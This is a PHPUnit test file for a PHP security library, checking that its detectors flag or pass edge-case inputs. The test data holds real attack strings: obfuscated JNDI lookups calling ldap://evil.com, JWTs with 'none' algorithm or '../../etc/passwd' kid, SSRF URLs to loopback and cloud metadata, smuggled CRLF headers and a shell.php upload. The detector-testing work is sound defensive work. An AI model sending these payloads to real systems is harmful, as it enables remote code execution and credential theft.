<?php

declare(strict_types=1);

/**
 * Copyright (c) 2026 erik <erik@erik.xyz> — https://erik.xyz
 */

namespace Erikwang2013\Security\Tests\Detector;

use Erikwang2013\Security\Detector\AbstractRegexDetector;
use Erikwang2013\Security\Detector\CorsDetector;
use Erikwang2013\Security\Detector\DataLeakDetector;
use Erikwang2013\Security\Detector\DnsRebindingDetector;
use Erikwang2013\Security\Detector\JndiInjectionDetector;
use Erikwang2013\Security\Detector\JwtAttackDetector;
use Erikwang2013\Security\Detector\OpenRedirectDetector;
use Erikwang2013\Security\Detector\PrototypePollutionDetector;
use Erikwang2013\Security\Detector\RequestSmugglingDetector;
use Erikwang2013\Security\Detector\SsrfDetector;
use Erikwang2013\Security\Detector\UploadDetector;
use Erikwang2013\Security\Detector\WebSocketDetector;
use PHPUnit\Framework\TestCase;

class DetectorEdgeCasesTest extends TestCase
{
    // ──────────────── AbstractRegexDetector ────────────────

    public function testRegexDetectorFindsAttackInHeadOfLargePayload(): void
    {
        $detector = new TruncTestDetector();
        $result = $detector->detect(['x' => 'attack-marker' . str_repeat('a', 70000)]);

        $this->assertNotEmpty($result, 'Attack near the start of a >64KB payload must be detected');
    }

    public function testRegexDetectorFindsAttackInTailOfLargePayload(): void
    {
        $detector = new TruncTestDetector();
        $result = $detector->detect(['x' => str_repeat('a', 70000) . 'attack-marker']);

        $this->assertNotEmpty($result, 'Attack near the end of a >64KB payload must be detected');
    }

    public function testRegexDetectorBlindInMiddleGapOfHugePayload(): void
    {
        $detector = new TruncTestDetector();
        $result = $detector->detect(['x' => str_repeat('a', 70000) . 'attack-marker' . str_repeat('a', 70000)]);

        $this->assertEmpty($result, 'Attack fully inside the truncated middle gap is invisible (documented 64KB head+tail scan)');
    }

    public function testRegexDetectorSkipsInvalidPatternAndContinues(): void
    {
        $logFile = sys_get_temp_dir() . '/sec_errlog_' . uniqid() . '.log';
        $oldLog = ini_get('error_log');
        ini_set('error_log', $logFile);
        // preg_match() itself emits an E_WARNING for the invalid pattern before
        // the detector's error_log() fallback runs; swallow it here so the
        // detector's own handling can be asserted (see test report — the
        // warning is uncaught in production and trips failOnWarning builds).
        set_error_handler(static fn () => true, E_WARNING);
        try {
            $detector = new BadRegexDetector();
            $result = $detector->detect(['x' => 'valid-marker here']);
        } finally {
            restore_error_handler();
            ini_set('error_log', $oldLog);
        }

        $this->assertNotEmpty($result, 'Valid patterns must still run after an invalid one');
        $this->assertSame('bad_regex', $result[0]->type);
        $this->assertFileExists($logFile);
        $this->assertStringContainsString('Invalid regex pattern', (string) file_get_contents($logFile));
        @unlink($logFile);
    }

    public function testRegexDetectorDoesNotLogBacktrackLimitAsInvalidPattern(): void
    {
        $logFile = sys_get_temp_dir() . '/sec_errlog_' . uniqid() . '.log';
        $oldLog = ini_get('error_log');
        ini_set('error_log', $logFile);
        set_error_handler(static fn () => true, E_WARNING);
        try {
            $detector = new BacktrackLimitDetector();
            $result = $detector->detect(['x' => str_repeat('select from ', 5000)]);
        } finally {
            restore_error_handler();
            ini_set('error_log', $oldLog);
        }

        $this->assertEmpty($result);
        $this->assertFalse(is_file($logFile), 'A backtrack-limit hit is not an invalid pattern');
        @unlink($logFile);
    }

    public function testRegexDetectorPriorityDefaultsToZero(): void
    {
        $this->assertSame(0, (new TruncTestDetector())->priority());
    }

    public function testRegexDetectorReportsFieldAndPayload(): void
    {
        $result = (new TruncTestDetector())->detect(['comment' => 'x attack-marker y']);

        $this->assertCount(1, $result);
        $this->assertSame('comment', $result[0]->field);
        $this->assertSame('x attack-marker y', $result[0]->payload);
        $this->assertSame('high', $result[0]->severity);
    }

    // ──────────────── DataLeakDetector ────────────────

    public function testDataLeakRejectsCardWithoutValidLuhn(): void
    {
        $detector = new DataLeakDetector();
        $result = $detector->detect(['x' => '4111-1111-1111-1112']);

        $this->assertEmpty($result, 'Card-shaped number failing Luhn must be filtered out');
    }

    public function testDataLeakKeepsOnlyLuhnValidCardAmongMultiple(): void
    {
        $detector = new DataLeakDetector();
        $result = $detector->detect([
            'bad' => '4111-1111-1111-1112',
            'good' => '4111-1111-1111-1111',
        ]);

        $this->assertCount(1, $result);
        $this->assertSame('good', $result[0]->field);
    }

    public function testDataLeakMasksLongSecrets(): void
    {
        $detector = new DataLeakDetector();
        $result = $detector->detect([
            'x' => 'aws_secret_access_key = "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"',
        ]);

        $this->assertNotEmpty($result);
        $this->assertStringStartsWith('aws_secret', $result[0]->payload);
        $this->assertStringContainsString('***', $result[0]->payload);
        $this->assertStringEndsWith('6789"', $result[0]->payload);
        $this->assertStringNotContainsString('AbCdEfGhIjKl', $result[0]->payload, 'Full secret must not appear');
    }

    // ──────────────── JwtAttackDetector ────────────────

    public function testJwtHeaderThatIsNotJsonIsSkipped(): void
    {
        $detector = new JwtAttackDetector();
        $header = $this->b64('not json');
        $result = $detector->detect(['x' => "{$header}.eyJhZG1pbiI6dHJ1ZX0.c2ln"]);

        $this->assertEmpty($result, 'JWT with undecodable header JSON must not trigger');
    }

    public function testJwtNonStringAlgAndKidAreIgnored(): void
    {
        $detector = new JwtAttackDetector();
        $header = $this->b64('{"alg":{},"kid":[]}');
        $result = $detector->detect(['x' => "{$header}.eyJ1c2VyIjoiYWRtaW4ifQ.sig"]);

        $this->assertEmpty($result, 'Non-string alg/kid must not crash the detector');
    }

    public function testJwtUppercaseNoneAlgDetected(): void
    {
        $detector = new JwtAttackDetector();
        $header = $this->b64('{"alg":"NONE"}');
        $result = $detector->detect(['x' => "{$header}.eyJhZG1pbiI6dHJ1ZX0."]);

        $this->assertNotEmpty($result);
        $this->assertSame('critical', $result[0]->severity);
    }

    public function testJwtKidWithPipeDetected(): void
    {
        $detector = new JwtAttackDetector();
        $header = $this->b64('{"alg":"HS256","kid":"a|b"}');
        $result = $detector->detect(['x' => "{$header}.eyJ1c2VyIjoiYWRtaW4ifQ.sig"]);

        $this->assertNotEmpty($result);
        $this->assertSame('critical', $result[0]->severity);
    }

    public function testJwtKidWithTraversalDetected(): void
    {
        $detector = new JwtAttackDetector();
        $header = $this->b64('{"alg":"HS256","kid":"../../etc/passwd"}');
        $result = $detector->detect(['x' => "{$header}.eyJ1c2VyIjoiYWRtaW4ifQ.sig"]);

        $this->assertNotEmpty($result);
    }

    public function testJwtHmacWithPlainKidIsNotFlagged(): void
    {
        $detector = new JwtAttackDetector();
        $header = $this->b64('{"alg":"HS256","kid":"key1"}');
        $result = $detector->detect(['x' => "{$header}.eyJ1c2VyIjoiYWRtaW4ifQ.sig"]);

        $this->assertEmpty($result, 'HMAC JWT with a plain kid must pass');
    }

    public function testJwtKidTraversalDetectedForAnyAlg(): void
    {
        $detector = new JwtAttackDetector();

        $header = $this->b64('{"alg":"RS256","kid":"../../etc/passwd"}');
        $result = $detector->detect(['x' => "{$header}.eyJ1c2VyIjoiYWRtaW4ifQ.sig"]);
        $this->assertNotEmpty($result, 'kid traversal is dangerous for non-HMAC algorithms too');
        $this->assertSame('critical', $result[0]->severity);

        $header = $this->b64('{"alg":{},"kid":"../../etc/passwd"}');
        $this->assertNotEmpty(
            $detector->detect(['x' => "{$header}.eyJ1c2VyIjoiYWRtaW4ifQ.sig"]),
            'kid traversal must be checked even when alg is malformed'
        );
    }

    // ──────────────── JndiInjectionDetector ────────────────

    public function testJndiObfuscatedLookupSchemesDetected(): void
    {
        $detector = new JndiInjectionDetector();

        foreach ([
            '${jndi:${lower:l}${lower:d}ap://evil.com/a}',
            '${jndi:${::-l}dap://evil.com/a}',
            '${j${lower:n}di:ldap://evil.com/a}',
            '${${lower:j}ndi:ldap://evil.com/a}',
        ] as $payload) {
            $result = $detector->detect(['x' => $payload]);
            $this->assertNotEmpty($result, "{$payload} must be flagged");
            $this->assertSame('critical', $result[0]->severity);
        }
    }

    public function testJwtEmptySignatureDetected(): void
    {
        $detector = new JwtAttackDetector();
        $header = $this->b64('{"alg":"RS256"}');
        $result = $detector->detect(['x' => "{$header}.eyJ1c2VyIjoiam9obiJ9."]);

        $this->assertNotEmpty($result);
        $this->assertSame('critical', $result[0]->severity);
    }

    // ──────────────── PrototypePollutionDetector ────────────────

    public function testProtoPollutionDirectKeyWithStringValue(): void
    {
        $detector = new PrototypePollutionDetector();
        $result = $detector->detect(['constructor' => 'just a string']);

        $this->assertNotEmpty($result);
        $this->assertSame('critical', $result[0]->severity);
        $this->assertSame('{payload encoding failed}', $result[0]->payload);
    }

    public function testProtoPollutionDefineSetterDetected(): void
    {
        $detector = new PrototypePollutionDetector();
        $result = $detector->detect(['x' => 'obj.__defineSetter__("x",fn)']);

        $this->assertNotEmpty($result);
    }

    public function testProtoPollutionObjectStaticMethodDetected(): void
    {
        $detector = new PrototypePollutionDetector();
        $result = $detector->detect(['x' => 'Object.create(proto)']);

        $this->assertNotEmpty($result);
    }

    public function testProtoPollutionMethodOverrideAssignmentDetected(): void
    {
        $detector = new PrototypePollutionDetector();
        $result = $detector->detect(['x' => 'obj.toString=function(){}']);

        $this->assertNotEmpty($result);
        $this->assertSame('high', $result[0]->severity);
    }

    // ──────────────── DnsRebindingDetector ────────────────

    public function testDnsRebindingHostWithPortStripped(): void
    {
        $detector = new DnsRebindingDetector();
        $result = $detector->detect(['_server.HTTP_HOST' => '127.0.0.1:8080']);

        $this->assertNotEmpty($result);
        $this->assertSame('critical', $result[0]->severity);
    }

    public function testDnsRebindingIpv6WithPortStripped(): void
    {
        $detector = new DnsRebindingDetector();
        $result = $detector->detect(['_server.HTTP_HOST' => '[::1]:8080']);

        $this->assertNotEmpty($result);
        $this->assertSame('critical', $result[0]->severity);
    }

    public function testDnsRebindingSingleLabelHostnameIsMedium(): void
    {
        $detector = new DnsRebindingDetector();
        $result = $detector->detect(['_server.HTTP_HOST' => 'intranet']);

        $this->assertNotEmpty($result);
        $this->assertSame('medium', $result[0]->severity);
    }

    public function testDnsRebindingDotLocalHostnameIsNotFlagged(): void
    {
        $detector = new DnsRebindingDetector();
        $result = $detector->detect(['_server.HTTP_HOST' => 'myhost.local']);

        $this->assertEmpty($result);
    }

    public function testDnsRebindingRawIpInOtherFieldIsNotFlagged(): void
    {
        $detector = new DnsRebindingDetector();
        $result = $detector->detect(['ip' => '127.0.0.1']);

        $this->assertEmpty($result, 'Bare IP in a form field must not trigger host checks');
    }

    public function testDnsRebindingNormalizesCaseTrailingDotAndNumericShorthand(): void
    {
        $detector = new DnsRebindingDetector();

        foreach (['localhost.', 'LOCALHOST', '127.0.0.1.', '127.1', '2130706433', '0x7f000001'] as $host) {
            $result = $detector->detect(['_server.HTTP_HOST' => $host]);

            $this->assertNotEmpty($result, "{$host} must be flagged");
            $this->assertSame('critical', $result[0]->severity, $host);
        }
    }

    // ──────────────── UploadDetector ────────────────

    public function testUploadFlagsExtensionWhenTmpFileMissing(): void
    {
        $detector = new UploadDetector();
        $result = $detector->detect(['file' => ['name' => 'evil.php', 'tmp_name' => '/nonexistent/file.php']]);

        $this->assertNotEmpty($result);
        $this->assertSame('high', $result[0]->severity);
        $this->assertStringContainsString('php', $result[0]->detail);
    }

    public function testUploadAllowsCaseInsensitiveSafeExtension(): void
    {
        $detector = new UploadDetector();
        $result = $detector->detect(['file' => ['name' => 'photo.JPG', 'tmp_name' => '/nonexistent/x']]);

        $this->assertEmpty($result);
    }

    public function testUploadAllowsExtensionlessName(): void
    {
        $detector = new UploadDetector();
        $result = $detector->detect(['file' => ['name' => 'README', 'tmp_name' => '/nonexistent/x']]);

        $this->assertEmpty($result);
    }

    public function testUploadFlagsDotfileExtension(): void
    {
        $detector = new UploadDetector();
        $result = $detector->detect(['file' => ['name' => '.env', 'tmp_name' => '/nonexistent/x']]);

        $this->assertNotEmpty($result);
    }

    public function testUploadFlagsOneBadFileInMultiUpload(): void
    {
        $detector = new UploadDetector();
        $result = $detector->detect([
            'files' => [
                'name' => ['ok.jpg', 'shell.php'],
                'tmp_name' => ['/tmp/a', '/tmp/b'],
                'size' => [1, 1],
                'error' => [0, 0],
            ],
        ]);

        $this->assertNotEmpty($result);
        $this->assertSame('upload', $result[0]->type);
    }

    public function testUploadFlagsNestedMultiFileArray(): void
    {
        $detector = new UploadDetector();
        $result = $detector->detect([
            'files' => [
                'name' => [['shell.php'], ['ok.jpg']],
                'tmp_name' => [['/tmp/a'], ['/tmp/b']],
                'size' => [[1], [1]],
                'error' => [[0], [0]],
            ],
        ]);

        $this->assertNotEmpty($result, 'files[i][j] deep nesting must be flattened and scanned');
    }

    public function testUploadHandlesNonStringNameAndDirectoryTmpPath(): void
    {
        $detector = new UploadDetector();

        $this->assertSame([], $detector->detect(['file' => ['name' => 123, 'tmp_name' => '/nonexistent']]));
        $this->assertSame([], $detector->detect(['file' => ['name' => 'photo.jpg', 'tmp_name' => sys_get_temp_dir()]]));
    }

    // ──────────────── SsrfDetector ────────────────

    public function testSsrfDetectsEquivalentIpv6LoopbackAndMappedSpellings(): void
    {
        $detector = new SsrfDetector();

        foreach ([
            'http://[0:0:0:0:0:0:0:1]/',
            'http://[::ffff:7f00:0001]/',
            'http://[0:0:0:0:0:ffff:127.0.0.1]/',
            'http://[::127.0.0.1]/',
            'http://[::]/',
        ] as $url) {
            $this->assertNotEmpty($detector->detect(['url' => $url]), "{$url} must be flagged");
        }

        $this->assertEmpty($detector->detect(['url' => 'http://[2001:db8::1]/']), 'Public IPv6 must pass');
    }

    public function testSsrfDetectsIpv6LinkLocalAndUniqueLocal(): void
    {
        $detector = new SsrfDetector();

        foreach (['fe80::1', 'fd00::1'] as $host) {
            $result = $detector->detect(['url' => "http://[{$host}]/"]);
            $this->assertNotEmpty($result, "{$host} must be flagged");
        }
    }

    public function testSsrfDetectsProtocolRelativeInternalHosts(): void
    {
        $detector = new SsrfDetector();

        foreach (['//localhost/admin', '//127.0.0.1/admin', '//10.0.0.5/x', '//169.254.169.254/latest'] as $url) {
            $this->assertNotEmpty($detector->detect(['url' => $url]), "{$url} must be flagged");
        }
        $this->assertEmpty($detector->detect(['url' => '//example.com/path']));
    }

    // ──────────────── RequestSmugglingDetector ────────────────

    public function testSmugglingObscuredTransferEncodingDetected(): void
    {
        $detector = new RequestSmugglingDetector();
        $result = $detector->detect(['x' => 'Transfer-Encoding: x']);

        $this->assertNotEmpty($result);
    }

    public function testSmugglingFoldedHeaderDetected(): void
    {
        $detector = new RequestSmugglingDetector();
        $result = $detector->detect(["x" => "Foo: bar\n Content-Length: 5"]);

        $this->assertNotEmpty($result);
        $this->assertSame('medium', $result[0]->severity);
    }

    public function testSmugglingInjectedContentLengthDetected(): void
    {
        $detector = new RequestSmugglingDetector();
        $result = $detector->detect(['x' => "foo\r\nContent-Length: 5"]);

        $this->assertNotEmpty($result);
    }

    public function testSmugglingDualTransferEncodingIsCritical(): void
    {
        $detector = new RequestSmugglingDetector();
        $result = $detector->detect(['x' => "Transfer-Encoding: chunked\r\nTransfer-Encoding: identity"]);

        $this->assertNotEmpty($result);
        $this->assertContains('critical', array_column($result, 'severity'));
    }

    // ──────────────── WebSocketDetector ────────────────

    public function testWebSocketRawUrlDetected(): void
    {
        $detector = new WebSocketDetector();
        $result = $detector->detect(['x' => 'ws://evil.com/socket']);

        $this->assertNotEmpty($result);
        $this->assertSame('medium', $result[0]->severity);
    }

    public function testWebSocketSecKeyInjectionDetected(): void
    {
        $detector = new WebSocketDetector();
        $result = $detector->detect(['x' => "foo\r\nSec-WebSocket-Key: abc"]);

        $this->assertNotEmpty($result);
        $this->assertSame('high', $result[0]->severity);
    }

    public function testWebSocketLegitimateOriginNotFlagged(): void
    {
        $detector = new WebSocketDetector();
        $result = $detector->detect(['x' => "foo\r\nOrigin: https://example.com\r\n"]);

        $this->assertEmpty($result, 'Legitimate https origin must pass the suspicious-origin pattern');
    }

    // ──────────────── CorsDetector ────────────────

    public function testCorsMaxAgeInjectionIsLowSeverity(): void
    {
        $detector = new CorsDetector();
        $result = $detector->detect(['x' => "foo\r\nAccess-Control-Max-Age: 3600"]);

        $this->assertNotEmpty($result);
        $this->assertSame('low', $result[0]->severity);
    }

    public function testCorsPreflightRequestMethodInjection(): void
    {
        $detector = new CorsDetector();
        $result = $detector->detect(['x' => "foo\r\nAccess-Control-Request-Method: DELETE"]);

        $this->assertNotEmpty($result);
        $this->assertSame('medium', $result[0]->severity);
    }

    // ──────────────── OpenRedirectDetector ────────────────

    public function testOpenRedirectDetectsMixedSlashesAndSchemelessHost(): void
    {
        $detector = new OpenRedirectDetector();

        foreach (['/\\evil.com/x', '\\/evil.com/x', '\\\\evil.com/x', 'https:evil.com/x'] as $url) {
            $this->assertNotEmpty($detector->detect(['next' => $url]), "{$url} must be flagged");
        }
        $this->assertEmpty($detector->detect(['next' => '/dashboard']));
    }

    // ──────────────── helpers ────────────────

    private function b64(string $data): string
    {
        return rtrim(strtr(base64_encode($data), '+/', '-_'), '=');
    }
}

/**
 * Detector used to exercise AbstractRegexDetector truncation behavior.
 */
class TruncTestDetector extends AbstractRegexDetector
{
    public function name(): string
    {
        return 'trunc_test';
    }

    protected function patterns(): array
    {
        return ['/attack-marker/' => ['severity' => 'high', 'detail' => 'marker found']];
    }
}

/**
 * Detector with one invalid regex to exercise the error_log + continue path.
 */
class BadRegexDetector extends AbstractRegexDetector
{
    public function name(): string
    {
        return 'bad_regex';
    }

    protected function patterns(): array
    {
        return [
            '/(unclosed/' => ['severity' => 'high', 'detail' => 'broken'],
            '/valid-marker/' => ['severity' => 'high', 'detail' => 'ok'],
        ];
    }
}

/**
 * Detector whose pattern exhausts PCRE's backtrack limit on a padded subject.
 */
class BacktrackLimitDetector extends AbstractRegexDetector
{
    public function name(): string
    {
        return 'backtrack_limit';
    }

    protected function patterns(): array
    {
        return [
            '/(?:^|\s)select\b[^;]*\bfrom\b[^;]*\bwhere\b/i'
                => ['severity' => 'high', 'detail' => 'sql-ish'],
        ];
    }
}
